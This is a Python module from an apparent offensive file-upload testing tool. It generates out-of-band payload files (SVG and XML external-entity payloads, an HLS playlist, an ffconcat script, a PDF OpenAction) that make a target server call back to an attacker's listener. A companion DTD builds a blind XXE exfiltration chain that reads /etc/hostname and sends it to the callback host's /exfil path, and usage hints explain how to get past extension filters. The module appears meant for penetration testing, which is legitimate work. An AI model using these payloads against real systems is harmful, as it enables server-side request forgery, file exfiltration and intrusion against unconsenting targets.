"""Out-of-band vectors: files that make the *server* reach out to you.

When a sink processes an upload silently -- a thumbnailer, an XML parser, a
video transcoder -- nothing comes back in the response. The way to prove it is
a file that causes an outbound request to a host you control, so the hit lands
in your listener (``upload-arsenal listen``) or collaborator.

Every artifact here points at the callback host. Generate with
``--callback-host`` to bake in the real one, or generate with the placeholder
and let the ``listen --arm`` step rewrite the URLs before you send -- the CLI
warns when a run still carries the placeholder, so nothing proves nothing by
accident.

Reference: CWE-918 / CWE-611, and the "Limited File Uploads" and "Advanced"
sections of the HTB File Upload Attacks module.
"""
from __future__ import annotations

from ..core import register, Context, Artifact


def _svg_remote_image(host: str) -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<svg xmlns="http://www.w3.org/2000/svg"\n'
        '     xmlns:xlink="http://www.w3.org/1999/xlink"\n'
        '     width="100" height="100">\n'
        f'  <image xlink:href="http://{host}/svg-image" width="100" height="100"/>\n'
        "</svg>\n"
    )


def _svg_xxe(host: str) -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "http://{host}/svg-xxe"> ]>\n'
        '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">\n'
        "  <text x=\"10\" y=\"20\">&xxe;</text>\n"
        "</svg>\n"
    )


def _xml_oob_dtd(host: str) -> str:
    """Parameter-entity form: works when the parser blocks plain entities."""
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<!DOCTYPE root [\n"
        f'  <!ENTITY % remote SYSTEM "http://{host}/oob.dtd">\n'
        "  %remote;\n"
        "]>\n"
        "<root>upload-arsenal</root>\n"
    )


def _oob_dtd(host: str) -> str:
    """The DTD to host on your listener for the blind-exfil chain."""
    return (
        '<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/'
        'resource=/etc/hostname">\n'
        "<!ENTITY % wrap \"<!ENTITY &#37; send SYSTEM "
        f"'http://{host}/exfil?d=%file;'>\">\n"
        "%wrap;\n"
        "%send;\n"
    )


def _m3u8(host: str) -> str:
    return (
        "#EXTM3U\n"
        "#EXT-X-VERSION:3\n"
        "#EXT-X-TARGETDURATION:10\n"
        "#EXT-X-MEDIA-SEQUENCE:0\n"
        "#EXTINF:10.0,\n"
        f"http://{host}/hls-segment-1.ts\n"
        "#EXTINF:10.0,\n"
        f"http://{host}/hls-segment-2.ts\n"
        "#EXT-X-ENDLIST\n"
    )


def _ffconcat(host: str) -> str:
    return (
        "ffconcat version 1.0\n"
        f"file http://{host}/ffconcat-probe\n"
        "duration 1\n"
    )


def _pdf_remote(host: str) -> bytes:
    """Small PDF whose OpenAction fetches a remote URI."""
    body = (
        "%PDF-1.5\n"
        "1 0 obj<</Type/Catalog/Pages 2 0 R/OpenAction 5 0 R>>endobj\n"
        "2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n"
        "3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\n"
        f"5 0 obj<</Type/Action/S/URI/URI(http://{host}/pdf-openaction)>>endobj\n"
        "trailer<</Root 1 0 R>>\n"
        "%%EOF\n"
    )
    return body.encode()


@register("oob-callback", category="oob", risk="active",
          description="Files that make the server call back to your listener.",
          reference="CWE-918")
def oob_callback(ctx: Context):
    host = ctx.callback_host
    items = [
        ("oob/remote_image.svg", _svg_remote_image(host),
         "SVG referencing a remote image.",
         "Upload where SVGs are rasterised (thumbnailer, PDF export)."),
        ("oob/xxe_http.svg", _svg_xxe(host),
         "SVG with an HTTP external entity.",
         "Upload where the SVG is parsed as XML."),
        ("oob/xxe_param.xml", _xml_oob_dtd(host),
         "XML pulling a remote DTD via a parameter entity.",
         "Use when plain external entities are blocked. Serve oob.dtd next to "
         "your listener."),
        ("oob/oob.dtd", _oob_dtd(host),
         "Companion DTD for the blind chain (host this, do not upload it).",
         "Serve from http://%s/oob.dtd for xxe_param.xml." % host),
        ("oob/playlist.m3u8", _m3u8(host),
         "HLS playlist whose segments are remote URLs.",
         "Upload where ffmpeg ingests video/playlists."),
        ("oob/probe.ffconcat", _ffconcat(host),
         "ffconcat demuxer script fetching a remote file.",
         "Rename to .avi/.mp4 if the extension is filtered."),
        ("oob/openaction.pdf", _pdf_remote(host),
         "PDF whose OpenAction fetches a remote URI.",
         "Upload where PDFs are rendered or previewed server-side."),
    ]
    for relpath, data, desc, usage in items:
        yield Artifact(
            relpath=relpath, data=data, technique="oob-callback",
            category="oob", risk="active", description=desc,
            usage=usage + f" Watch {host} for the hit.",
            reference="CWE-918",
        )
